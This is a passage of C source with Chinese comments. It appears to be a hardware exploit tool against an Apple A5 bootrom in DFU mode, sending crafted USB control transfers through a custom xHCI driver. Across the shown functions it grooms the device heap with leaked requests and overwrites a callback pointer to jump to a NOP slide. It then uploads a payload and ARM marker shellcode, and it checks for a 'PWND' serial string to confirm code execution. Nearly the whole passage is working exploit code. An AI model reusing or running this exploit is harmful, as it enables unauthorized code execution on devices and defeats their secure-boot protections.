    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("stall(02/03) cc=%lu\n", cc);
    g_asyncSetupDelay = 12000;
    for (i = 0; i < 620; i++) {
        unsigned long s = 0;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &s);
    }
    g_asyncSetupDelay = 0;
    printf("leaks 620 done\n");

    {
        unsigned long old = g_ctrl_to;
        g_ctrl_to = 60;
        cc = 0;
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
        g_ctrl_to = old;
        printf("no_leak cc=%lu\n", cc);
    }

    printf("USB reset...\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    printf("after reset state=%d\n", a7_dfu_state());

    /* P1：合规的 21/01 wLength=0x40，只发 1 个 0x40 包 */
    memset(data, 0xCC, sizeof(data));
    cc = 0; g_lastResid = 0;
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x40, 1500, &cc);
    printf("P1 21/01 w=0x40 d=0x40  cc=%lu resid=0x%lX\n", cc, g_lastResid);
    printf("   -> state=%d\n", a7_dfu_state());

    /* P2：ZLP DNLOAD */
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("P2 ZLP DNLOAD cc=%lu\n", cc);
    printf("   -> state=%d\n", a7_dfu_state());
    printf("   -> state=%d\n", a7_dfu_state());

    /* P3：超过 wLength 的那笔（2 个 0x40 包） */
    memset(data, 0xCC, sizeof(data));
    cc = 0; g_lastResid = 0;
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x80, 1500, &cc);
    printf("P3 21/01 w=0x40 d=0x80  cc=%lu resid=0x%lX\n", cc, g_lastResid);
    printf("   -> state=%d\n", a7_dfu_state());

    return 0;
}

/* a5s2a <port>：用异步提交 + Stop Endpoint 看“128/64”那笔到底传了多少字节。
   resid=0x40 → 只传了 64B（卡在第 2 个包）；resid=0 → 128B 都传了（卡在状态阶段）。 */
static int a5s2a_probe(unsigned long port)
{
    unsigned long die[2], cc = 0;
    unsigned char data[0x800];
    unsigned long sent = 0;

    die[0] = (ULONG)port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    printf("after reset state=%d\n", a7_dfu_state());

    memset(data, 0xCC, sizeof(data));
    g_asyncDataLen = 0x80;
    g_asyncSetupDelay = 0;
    cc = async_ctrl(0x21, 1, 0, 0, 0x40, data, 30000, &sent);
    g_asyncDataLen = 0;
    printf("A1 async 21/01 w=0x40 d=0x80 (30ms) cc=0x%lX sent=0x%lX resid=0x%lX\n",
           cc, sent, g_lastResid);

    printf("A2 GET_STATUS -> cc?/state=%d (g_lastResid=0x%lX)\n", a7_dfu_state(), g_lastResid);
    return 0;
}

/* a5s2b <port>：结构对照
   P1: 21/01 w=0x40 d=0x40（1 包，合规）
   T2: 21/01 w=0x80 d=0x80（2 包，合规：wLength 与数据等长）
   T3: 21/01 w=0x40 d=0x80（2 包，数据 > wLength） */
static int a5s2b_probe(unsigned long port)
{
    unsigned long die[2], cc = 0;
    unsigned char data[0x800];

    die[0] = (ULONG)port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    printf("after reset state=%d\n", a7_dfu_state());

    memset(data, 0xCC, sizeof(data));
    cc = 0; g_lastResid = 0;
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x40, 1500, &cc);
    printf("P1 w=0x40 d=0x40  cc=%lu resid=0x%lX\n", cc, g_lastResid);
    printf("   -> state=%d\n", a7_dfu_state());

    cc = 0; g_lastResid = 0;
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x80, data, 0x80, 1500, &cc);
    printf("T2 w=0x80 d=0x80  cc=%lu resid=0x%lX\n", cc, g_lastResid);
    printf("   -> state=%d\n", a7_dfu_state());

    cc = 0; g_lastResid = 0;
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x80, 1500, &cc);
    printf("T3 w=0x40 d=0x80  cc=%lu resid=0x%lX\n", cc, g_lastResid);
    printf("   -> state=%d\n", a7_dfu_state());
    return 0;
}

/* splitest <port>：验证驱动的"数据阶段分段延迟"是否真的工作。
   S1: 21/01 w=0x80 d=0x80 不分段（2 包，合规，预期 sent=0x80）
   S2: 21/01 w=0x80 d=0x80 split@64 + 500µs（若分段机制可用也应 sent=0x80）
   S3: 21/01 w=0x40 d=0x80 split@64 + 500µs（超 wLength 的第 2 包是否 ACK） */
static int splitest_probe(unsigned long port)
{
    unsigned long die[2], cc = 0, sent = 0;
    unsigned char data[0x800];

    die[0] = (ULONG)port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    printf("after reset state=%d\n", a7_dfu_state());

    memset(data, 0xCC, sizeof(data));

    g_asyncDataLen = 0x80; g_asyncSetupDelay = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
    sent = 0; cc = 0; g_lastResid = 0;
    cc = async_ctrl(0x21, 1, 0, 0, 0x80, data, 1500, &sent);
    printf("S1 w=0x80 d=0x80 nosplit           cc=%lu sent=0x%lX resid=0x%lX  state=%d\n",
           cc, sent, g_lastResid, a7_dfu_state());

    g_asyncDataLen = 0x80; g_asyncSetupDelay = 0; g_asyncSplitLen = 0x40; g_asyncSplitDelayUs = 500;
    sent = 0; cc = 0; g_lastResid = 0;
    cc = async_ctrl(0x21, 1, 0, 0, 0x80, data, 1500, &sent);
    g_asyncDataLen = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
    printf("S2 w=0x80 d=0x80 split@64 + 500us cc=%lu sent=0x%lX resid=0x%lX  state=%d\n",
           cc, sent, g_lastResid, a7_dfu_state());

    /* S3：w=0x40 data=0x80（第 2 包超 wLength）在不同包间延迟下的结果。
       每次尝试前先端口复位（把上一轮搞僵的 EP0 救回来），再发 DFU CLRSTATUS
       21/04 把设备 state 清回 dfuIDLE(2)。 */
    {
        unsigned long delays[] = {100, 250, 436, 700, 1500, 3000};
        int i;
        for (i = 0; i < (int)(sizeof(delays) / sizeof(delays[0])); i++) {
            die[0] = (ULONG)port; die[1] = 0x103;
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(200);
            { int s0 = a7_dfu_state(); (void)s0; }   /* 复位后的第一笔先空读一次（暖场） */
            g_asyncDataLen = 0x80; g_asyncSetupDelay = 0;
            g_asyncSplitLen = 0x40; g_asyncSplitDelayUs = delays[i];
            sent = 0; cc = 0; g_lastResid = 0;
            cc = async_ctrl(0x21, 1, 0, 0, 0x40, data, 1500, &sent);
            g_asyncDataLen = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
            printf("S3 delay=%luus cc=%lu sent=0x%lX resid=0x%lX state=%d\n",
                   delays[i], cc, sent, g_lastResid, a7_dfu_state());
        }
    }
    return 0;
}

/* 阶段 3 脚本（A5X_S3_SCRIPT=步骤,步骤,...）：
     gs        读 DFU 状态
     nl        完整 no_leak（GET_DESCRIPTOR 129B 同步）
     nla       async 单包 IN（Data=64，随后 Stop+Restart，会带 Status ZLP）
     leak<us>  用 LEAK ioctl：提交 Setup+Data(129) 无 Status，DelayUs 后 Stop+ResetEP
     ov        overwrite（00/00 w=0x40 实发 0x80）
     pay       payload（21/01 w=640 实发 704）
     sub       只提交 Setup+Data64（无状态阶段）
     rb        rebuild slot
     wait<us>  忙等 */
static void run_s3_script(const char *steps)
{
    static unsigned char data[0x800];
    unsigned char buf[0x200];
    char copy[512];
    char *tok;
    unsigned long cc = 0, sent = 0;

    strncpy(copy, steps, sizeof(copy) - 1);
    copy[sizeof(copy) - 1] = 0;
    for (tok = strtok(copy, ","); tok; tok = strtok(NULL, ",")) {
        while (*tok == ' ') tok++;
        if (strcmp(tok, "gs") == 0) {
            printf("      [gs] state=%d\n", a7_dfu_state());
        } else if (strcmp(tok, "zlp") == 0) {
            /* DFU DNLOAD wLength=0：按 ROM 会把 state 置 6（dfuMANIFEST-SYNC）。 */
            cc = 0;
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            printf("      [zlp] 21/01 w=0 cc=%lu\n", cc);
        } else if (strcmp(tok, "nl") == 0) {
            ZeroMemory(buf, sizeof(buf));
            cc = 0;
            do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
            printf("      [nl] full no_leak cc=%lu\n", cc);
        } else if (strcmp(tok, "nla") == 0) {
            unsigned long s_nl = 0;
            unsigned long win_nl = getenv("A5ST_NL_WIN") ? strtoul(getenv("A5ST_NL_WIN"), NULL, 10) : 1500;
            g_asyncDataLen = 64; g_asyncSetupDelay = 0;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, win_nl, &s_nl);
            g_asyncDataLen = 0;
            printf("      [nla] async single-IN d=64/w=129 cc=%lu sent=%lu resid=0x%lX\n",
                   cc, s_nl, g_lastResid);
        } else if (strncmp(tok, "hs", 2) == 0) {
            /* 半截 no_leak：Setup(wLength=0x81) + Data 只给 64B（一个 IN 包），
               不发 Status TRB；等 delay 后 STOP(Stop EP + Reset EP + SetTRDeq)。 */
            unsigned long dly = strtoul(tok + 2, NULL, 10);
            unsigned long d6[2] = {0, 0};
            int r;
            if (!dly) dly = 500;
            cc = submit_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 64);
            busy_us(dly);
            r = ioctl(IMAG_XHCI_STOP, NULL, 0, d6, sizeof(d6), NULL);
            printf("      [hs] GET_DESC w=129 Data64, wait %luus, STOP+ResetEP rc=%d\n", dly, r);
        } else if (strncmp(tok, "leak", 4) == 0) {
            unsigned long dly = strtoul(tok + 4, NULL, 10);
            unsigned char lreq[16], lo[16];
            DWORD gl = 0;
            unsigned short v = 0x0304, ix = 0x040A, ln = 0x81;
            if (!dly) dly = 300;
            ZeroMemory(lreq, sizeof(lreq));
            ZeroMemory(lo, sizeof(lo));
            lreq[0] = 0x80; lreq[1] = 0x06;
            memcpy(lreq + 2, &v, 2);
            memcpy(lreq + 4, &ix, 2);
            memcpy(lreq + 6, &ln, 2);
            memcpy(lreq + 8, &dly, 4);
            ioctl(IMAG_XHCI_LEAK, lreq, sizeof(lreq), lo, sizeof(lo), &gl);
            printf("      [leak] half no_leak delay=%luus stopCc=%lu\n",
                   dly, ((unsigned long *)lo)[3]);
        } else if (strcmp(tok, "ov") == 0) {
            memset(data, 0xCC, 0x40);
            memcpy(data + 0x40, g_a5_overwrite, 0x40);
            g_asyncDataLen = 0x80; g_asyncSetupDelay = 400;
            g_asyncSplitLen = getenv("A5X_OV_SPLIT") ? strtoul(getenv("A5X_OV_SPLIT"), NULL, 10) : 0;
            g_asyncSplitDelayUs = getenv("A5X_OV_SPLIT_DELAY") ? strtoul(getenv("A5X_OV_SPLIT_DELAY"), NULL, 10) : 500;
            sent = 0; cc = 0;
            cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, 20000, &sent);
            g_asyncDataLen = 0; g_asyncSetupDelay = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
            printf("      [ov] overwrite 128/64 sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
        } else if (strcmp(tok, "pay") == 0) {
            memset(data, 0xCC, 0x40);
            memcpy(data + 0x40, g_a5_payload_8942, 640);
            g_asyncDataLen = 704; g_asyncSetupDelay = 1300;
            g_asyncSplitLen = getenv("A5X_PAY_SPLIT") ? strtoul(getenv("A5X_PAY_SPLIT"), NULL, 10) : 0;
            g_asyncSplitDelayUs = getenv("A5X_PAY_SPLIT_DELAY") ? strtoul(getenv("A5X_PAY_SPLIT_DELAY"), NULL, 10) : 1000;
            sent = 0; cc = 0;
            cc = async_ctrl(0x21, 1, 0, 0, 640, data, 20000, &sent);
            g_asyncDataLen = 0; g_asyncSetupDelay = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
            printf("      [pay] payload 704/640 sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
        } else if (strcmp(tok, "ovr") == 0) {
            /* a5mate 风格 raw overwrite：SETUP 00/00 w=0x40 + 两个 64B OUT，
               **不写 Status TRB**，数据发完短停（默认 1.5ms）就 Stop，
               然后下一条 SETUP 直接续上（参考实现中间没有任何 status/20ms 等待）。 */
            unsigned long stopUs = getenv("A5X_OV_STOP_US") ? strtoul(getenv("A5X_OV_STOP_US"), NULL, 10) : 1500;
            unsigned long setupUs = getenv("A5X_OVR_SETUP_US") ? strtoul(getenv("A5X_OVR_SETUP_US"), NULL, 10) : 0;
            memset(data, 0xCC, 0x40);
            memcpy(data + 0x40, g_a5_overwrite, 0x40);
            g_asyncDataLen = 0x80; g_asyncSetupDelay = setupUs;
            g_asyncSplitLen = getenv("A5X_OV_SPLIT") ? strtoul(getenv("A5X_OV_SPLIT"), NULL, 10) : 0;
            g_asyncSplitDelayUs = getenv("A5X_OV_SPLIT_DELAY") ? strtoul(getenv("A5X_OV_SPLIT_DELAY"), NULL, 10) : 500;
            g_asyncNoStatus = 1;
            sent = 0; cc = 0;
            cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, stopUs, &sent);
            g_asyncDataLen = 0; g_asyncSetupDelay = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
            g_asyncNoStatus = 0;
            printf("      [ovr] overwrite 128/64 no-status stop=%luus setup=%luus sent=%lu cc=%lu resid=0x%lX\n",
                   stopUs, setupUs, sent, cc, g_lastResid);
        } else if (strcmp(tok, "ovrp") == 0) {
            /* 不带 0xCC 垫包的 overwrite：SETUP 00/00 w=0x40 + 64B overwrite 单包（DATA1）。
               参考实现的 MAX3421E 首包 toggle 不匹配被设备丢弃，设备真正收到的就是
               第二包 overwrite（落在 64B 缓冲 offset 0，回调指针 +0x34 写 0x34000000）；
               xHC 首包 DATA1 会被设备收下，再垫 0xCC 会把 overwrite 挤到 +0x40，
               +0x34 的回调指针变成 0xCCCCCCCC → 一命中就跳飞/看门狗重启。 */
            unsigned long stopUs = getenv("A5X_OV_STOP_US") ? strtoul(getenv("A5X_OV_STOP_US"), NULL, 10) : 1500;
            unsigned long setupUs = getenv("A5X_OVR_SETUP_US") ? strtoul(getenv("A5X_OVR_SETUP_US"), NULL, 10) : 0;
            memcpy(data, g_a5_overwrite, 0x40);
            g_asyncDataLen = 0x40; g_asyncSetupDelay = setupUs;
            g_asyncNoStatus = 1;
            sent = 0; cc = 0;
            cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, data, stopUs, &sent);
            g_asyncDataLen = 0; g_asyncSetupDelay = 0; g_asyncNoStatus = 0;
            printf("      [ovrp] overwrite 64/64 no-prefix no-status stop=%luus setup=%luus sent=%lu cc=%lu resid=0x%lX\n",
                   stopUs, setupUs, sent, cc, g_lastResid);
        } else if (strcmp(tok, "payr") == 0) {
            /* a5mate 风格 raw payload：SETUP 21/01 w=0x280 + 11 包（0xCC + 10×payload），
               不写 Status TRB；发完短停（默认 1.5ms）Stop，调用方随即做 USB reset。 */
            unsigned long stopUs = getenv("A5X_PAY_STOP_US") ? strtoul(getenv("A5X_PAY_STOP_US"), NULL, 10) : 1500;
            unsigned long setupUs = getenv("A5X_PAYR_SETUP_US") ? strtoul(getenv("A5X_PAYR_SETUP_US"), NULL, 10) : 0;
            memset(data, 0xCC, 0x40);
            memcpy(data + 0x40, g_a5_payload_8942, 640);
            g_asyncDataLen = 704; g_asyncSetupDelay = setupUs;
            g_asyncSplitLen = getenv("A5X_PAY_SPLIT") ? strtoul(getenv("A5X_PAY_SPLIT"), NULL, 10) : 0;
            g_asyncSplitDelayUs = getenv("A5X_PAY_SPLIT_DELAY") ? strtoul(getenv("A5X_PAY_SPLIT_DELAY"), NULL, 10) : 1000;
            g_asyncNoStatus = 1;
            sent = 0; cc = 0;
            cc = async_ctrl(0x21, 1, 0, 0, 640, data, stopUs, &sent);
            g_asyncDataLen = 0; g_asyncSetupDelay = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
            g_asyncNoStatus = 0;
            printf("      [payr] payload 704/640 no-status stop=%luus setup=%luus sent=%lu cc=%lu resid=0x%lX\n",
                   stopUs, setupUs, sent, cc, g_lastResid);
        } else if (strcmp(tok, "payp") == 0) {
            /* 不带 0xCC 垫包的 payload：SETUP 21/01 w=0x280 + 640B（10 包）全是 payload[0..640]。
               参考实现前面垫一个 0xCC 包（MAX3421E 的 toggle 会把首包 ACK 丢弃），
               xHC 按规范用 DATA1 发首包、设备会真的收下 → 等价于 payload 整体后移 0x40、
               尾部少 64B。这里直接把纯 payload 当第一包数据发，让设备收到的 640B 恰好是 payload。 */
            unsigned long stopUs = getenv("A5X_PAY_STOP_US") ? strtoul(getenv("A5X_PAY_STOP_US"), NULL, 10) : 6000;
            memcpy(data, g_a5_payload_8942, 640);
            g_asyncDataLen = 640; g_asyncSetupDelay = 0;
            g_asyncNoStatus = 1;
            sent = 0; cc = 0;
            cc = async_ctrl(0x21, 1, 0, 0, 640, data, stopUs, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            printf("      [payp] payload 640/640 no-prefix no-status stop=%luus sent=%lu cc=%lu resid=0x%lX\n",
                   stopUs, sent, cc, g_lastResid);
        } else if (strcmp(tok, "sub") == 0) {
            cc = submit_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, 64);
            printf("      [sub] submit Setup+Data64 cc=%lu\n", cc);
        } else if (strcmp(tok, "rb") == 0) {
            unsigned long d6[2] = {0, 0};
            int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
            printf("      [rb] rebuild rc=%d slot=%lu st=%lu\n", r, d6[0], d6[1]);
        } else if (strncmp(tok, "wait", 4) == 0) {
            busy_us(strtoul(tok + 4, NULL, 10));
            printf("      [wait] %s us\n", tok + 4);
        } else {
            printf("      [?] unknown step %s\n", tok);
        }
    }
}

static void a5x_reset_wait_ms(void)
{
    const char *e = getenv("A5X_RESET_WAIT_MS");
    unsigned long ms = e ? strtoul(e, NULL, 10) : 500;
    if (ms) Sleep((DWORD)ms);
}

/* ============ A5 堆落点扫描（A5X_SCAN_LIST） ============
   ROM 侧的机制（已用 8942 ROM 反编译核对）：
     大包 SETUP 21/01 w=W 发出后被复位打断且设备侧只收下 K 包（W=(K+1)*0x40），
     退出重入 DFU 后：G_RCVD=K*0x40、G_LEN=W、G_BUF=旧 io_buffer+K*0x40、
     expected=W、offset=0。
     此时把 64 字节 overwrite（[0]=8 [4]=2 是 0x40 块头，+0x34 回调=0x34000000）
     作为 00/00 w=0x40 的数据发出去：它被写进 旧io_buffer+K*0x40（也就是块头位置），
     同时把 G_RCVD 凑满 W → 完成回调 FUN_3f00803c(W)：从当前 io_buffer 拷 W 字节
     全零到 0x34000000（= ARM NOP 滑梯）、offset=W、state=5。
     再发 21/01 w=0x280 的 640B payload：完成回调把它拷到 0x34000000+W。
     最后 USB 复位：FUN_3f0030f4(0x80) 清 EP0 挂起请求队列时调 FUN_3f0074e8：
     obj+0x14(callback) 被 overwrite 改成 0x34000000 → 滑过 W 字节零 → payload。
   所以 K 就是"overwrite 在旧 io_buffer 里的落点"的直接旋钮：
     目标 request 对象块头位于 旧io+0x640 时 K=25（参考实现）。
   每个 (K,P) 组合跑一遍完整循环；P = overwrite 前先排队的半截 GET_DESCRIPTOR
   请求个数（每个占一个 0x40 块，把堆里后来的 request 对象向后推）。 */
static int a5x_try_once(unsigned long K, int pads, int verbose)
{
    unsigned long die[2] = { 1, 0x103 };
    unsigned long cc = 0;
    unsigned char buf[0x100];
    static unsigned char data[0x1000];
    char ser[256];
    unsigned long W = (K + 1) * 0x40;
    int i;

    /* 0) 先来一笔合规的 21/01 w=0x40（1 包）：读满后 offset=0x40，
       GS@7 会把 offset 存进 0x3402d970 —— 这个值就是 DFU 退出后 boot
       拿来"解析镜像"的长度。若为 0，boot 会误判成合法空镜像而跑飞/重启
       （2026-12-22 扫描首组实测：漏了这笔，复位后设备直接重启回 iOS）。 */
    memset(data, 0xCC, 0x80);
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x40, 1500, &cc);
    if (verbose) printf("  [try K=%lu P=%d] 21/01 w=0x40 cc=%lu\n", K, pads, cc);

    /* 1) 推到 state=8（ZLP→6, GS→7, GS→8 且 offset=0） */
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);            /* ZLP → state=6 */
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);                 /* 6 → 7 */
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);                 /* 7 → 8, offset=0 */
    if (verbose) printf("  [try K=%lu P=%d] zlp/gs cc=%lu state=%u\n", K, pads, cc, buf[4]);

    /* 2) 大包：SETUP 21/01 w=W，只发 K 包=K*0x40（<W，未完成），随即端口复位。
       K=0 特例：wLength=0x40 但一个数据包都不发 → 用 LEAK ioctl 的
       SubmitInNoStatus（只写 Setup+Data TRB 后立刻 STOP/ResetEP）模拟，
       让设备只收下 SETUP（pending=0x40、G_BUF=A、G_RCVD=0），随后同样复位。 */
    memset(data, 0xCC, sizeof(data));
    if (K == 0) {
        unsigned char lreq[16], lo[16];
        DWORD gl = 0;
        unsigned short v0 = 0, ix0 = 0, ln0 = 0x40;
        unsigned long dly0 = 1500;
        ZeroMemory(lreq, sizeof(lreq));
        ZeroMemory(lo, sizeof(lo));
        lreq[0] = 0x21; lreq[1] = 1;
        memcpy(lreq + 2, &v0, 2);
        memcpy(lreq + 4, &ix0, 2);
        memcpy(lreq + 6, &ln0, 2);
        memcpy(lreq + 8, &dly0, 4);
        cc = ioctl(IMAG_XHCI_LEAK, lreq, sizeof(lreq), lo, sizeof(lo), &gl);
        if (verbose) printf("  [try] big w=0x%lX K=0 setup-only leak ioctl rc=%lu cc=%lu\n",
                            W, cc, ((unsigned long *)lo)[3]);
    } else {
        cc = submit_ctrl(0x21, 1, 0, 0, (int)W, data, (int)(K * 0x40));
        if (verbose) printf("  [try] big w=0x%lX K=%lu submit cc=%lu\n", W, K, cc);
    }
    memset(data, 0, sizeof(data));
    Sleep(getenv("A5X_BIG_WAIT_MS") ? strtoul(getenv("A5X_BIG_WAIT_MS"), NULL, 10) : 60);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(20);

    /* 3) P 个半截 GET_DESCRIPTOR(0x81)：每个在设备堆上排一个挂起的 request 对象
       改成可观测的 noStatus 异步 IN：打印 cc / sent / 回到的头几字节
       （若 sent=64 且数据以 A6 03 开头，说明设备真的把这个 IN 请求排进队并服务了，
       即 EP0 IN 队列的 MPS(+4) 非 0）。 */
    for (i = 0; i < pads; i++) {
        unsigned long dly = getenv("A5X_PAD_WAIT") ? strtoul(getenv("A5X_PAD_WAIT"), NULL, 10) : 400;
        unsigned long sent = 0;
        unsigned char *ld = (unsigned char *)g_a5LastData;
        g_asyncDataLen = 64; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, dly, &sent);
        g_asyncDataLen = 0; g_asyncNoStatus = 0;
        if (verbose) printf("  [try] hs#%d cc=%lu sent=%lu data=%02X %02X %02X %02X\n",
                            i + 1, cc, sent, ld[0], ld[1], ld[2], ld[3]);
    }

    /* 4) overwrite：SETUP 00/00 w=0x40 + 数据（无 Status）→ 写到 A+K*0x40
       - 默认：64B「块头格式」overwrite（假定块头对齐 0x40）。
       - A5X_TRY_SHORT=n：发 n 字节短包，直接写对象本体（假设块头相位偏 0x20，
         对象体就在 A+K*0x40）：n=24 时字段：[0]=0x80 flags，[4]=0x3402d7a0 描述符缓冲，
         [8]=-1，[0xc]=0x81 请求长度，[0x10]=0x40 已传，[0x14]=0x34000000 回调。
       短包会让 ROM 走完整结束分支（copy → iface+0x24 回调 → ZLP → 清 G_RCVD/G_LEN/G_BUF），
       因 24 != pending(0x680) 会把 DFU 状态置 10；offset 不变（=0），后续 payp 640B 会落 0x34000000。 */
    {
        const char *sse = getenv("A5X_TRY_SHORT");
        int slen = sse ? atoi(sse) : 0;
        unsigned long sent = 0;
        if (slen > 0 && slen <= 0x40) {
            ZeroMemory(data, 0x40);
            data[0] = 0x80;
            *(unsigned long *)(data + 4) = 0x3402d7a0;
            *(unsigned long *)(data + 8) = 0xFFFFFFFFu;
            *(unsigned long *)(data + 0x0c) = 0x81;
            *(unsigned long *)(data + 0x10) = 0x40;
            /* A5X_TRY_CB0=1：回调写 0（对照实验：若命中对象则 reset 时跳过回调、设备不应挂死） */
            *(unsigned long *)(data + 0x14) = getenv("A5X_TRY_CB0") ? 0ul : 0x34000000;
            g_asyncDataLen = (unsigned short)slen; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
            cc = async_ctrl(0x00, 0, 0, 0, 0x40, data, 1500, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            if (verbose) printf("  [try] ovrs(%d) sent=%lu cc=%lu resid=0x%lX\n",
                                slen, sent, cc, g_lastResid);
        } else {
            memcpy(data, g_a5_overwrite, 0x40);
            g_asyncDataLen = 0x40; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
            cc = async_ctrl(0x00, 0, 0, 0, 0x40, data, 1500, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            if (verbose) printf("  [try] ovr sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
        }
    }

    /* 5) payload 640B：21/01 w=0x280（无 Status）→ 落到 0x34000000+W */
    memcpy(data, g_a5_payload_8942, 640);
    g_asyncDataLen = 640; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
    {
        unsigned long sent = 0;
        cc = async_ctrl(0x21, 1, 0, 0, 0x280, data, 6000, &sent);
        if (verbose) printf("  [try] pay sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
    }
    g_asyncDataLen = 0; g_asyncNoStatus = 0;

    /* 6) 触发：USB 复位 → 取消 EP0 挂起请求 → 被改写的 callback → 0x34000000 */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);

    for (i = 0; i < 3; i++) {
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        if (strstr(ser, "PWND")) {
            printf("  >>> [K=%lu P=%d] PWND OK: %s\n", K, pads, ser);
            return 1;
        }
        if (ser[0]) break;
        Sleep(150);
    }
    if (verbose) printf("  [try] after trigger: %s\n", ser[0] ? ser : "(读不到)");
    return 0;
}


/* ============ A5 完整 a5mate 序列（2026-12-26，按仿真验证的顺序） ============
   仿真(a5emu_fullwin.py，含真机 boot 前置 0x98 分配)验证成功的步骤：
     halt(02/03) -> 620x GET_DESCRIPTOR(wLength=0x80) 挂起请求 -> no_leak(0x81)
     -> USB reset -> 21/01 w=0x40 + OUT 0x40 -> ZLP -> GET_STATUS x2
     -> 21/01 w=0x680 + 25 包(0x640) -> USB reset(DFU 退出->重入)
     -> 等重枚举 -> no_leak(0x81) -> 00/00 w=0x40 + overwrite(64)
     -> 21/01 w=0x280 + payload(640) -> USB reset(触发 callback) -> 查 PWND

   布局：重入后新 io_buf = 旧 io_buf - 0x240（boot 的 0x98 前置分配改变了
   分配器选择），victim(GET_DESCRIPTOR 0x81 的请求) 落在 旧 io_buf+0x660
   （块头 +0x640，callback +0x674 被 overwrite[0x34] 写成 0x34000000）。 */

/* A5 stage3 标记代码（ARM 模式 64B，位置无关）：
     ldr r0,=0x3402DE00 ; 把串号 ASCII 首 4 字节改成 "PWND"
     blx 0x7BFD          ; 0x7bfc() 用当前串号缓冲新建一个字符串描述符（槽位 2..9）
     strb r0,[0x3402C1A8]; 设备描述符 iSerialNumber = 新槽位
     return 0
   与真实 payload 走同一条 0x803c 拷贝 + callback 路径，只验证“打没打中/跳没跳”。 */
static const unsigned char g_a5_marker64[0x40] = {
    0x10, 0x40, 0x2D, 0xE9, 0x0C, 0x00, 0x9F, 0xE5,
    0x09, 0x10, 0xA0, 0xE3, 0x00, 0x10, 0xC0, 0xE5,
    0x00, 0x00, 0xA0, 0xE3, 0x10, 0x80, 0xBD, 0xE8,
    0xA8, 0xC1, 0x02, 0x34, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

static int a5mate_cmd(unsigned long port)
{
    unsigned long die[2] = { port, 0x103 };
    unsigned long cc = 0, sent = 0;
    unsigned char buf[0x100];
    static unsigned char data[0x1000];
    char ser[256];
    int i;
    const unsigned char *payload = g_a5_payload_8942;
    int leaks = getenv("A5MATE_LEAKS") ? atoi(getenv("A5MATE_LEAKS")) : 620;
    unsigned long gap = getenv("A5X_LEAK_GAP") ? strtoul(getenv("A5X_LEAK_GAP"), NULL, 10) : 1000;
    unsigned long padWait = getenv("A5X_PAD_WAIT") ? strtoul(getenv("A5X_PAD_WAIT"), NULL, 10) : 1000;
    unsigned long rst1 = getenv("A5MATE_RST1_MS") ? strtoul(getenv("A5MATE_RST1_MS"), NULL, 10) : 30;
    unsigned long rst2 = getenv("A5MATE_RST2_MS") ? strtoul(getenv("A5MATE_RST2_MS"), NULL, 10) : 200;
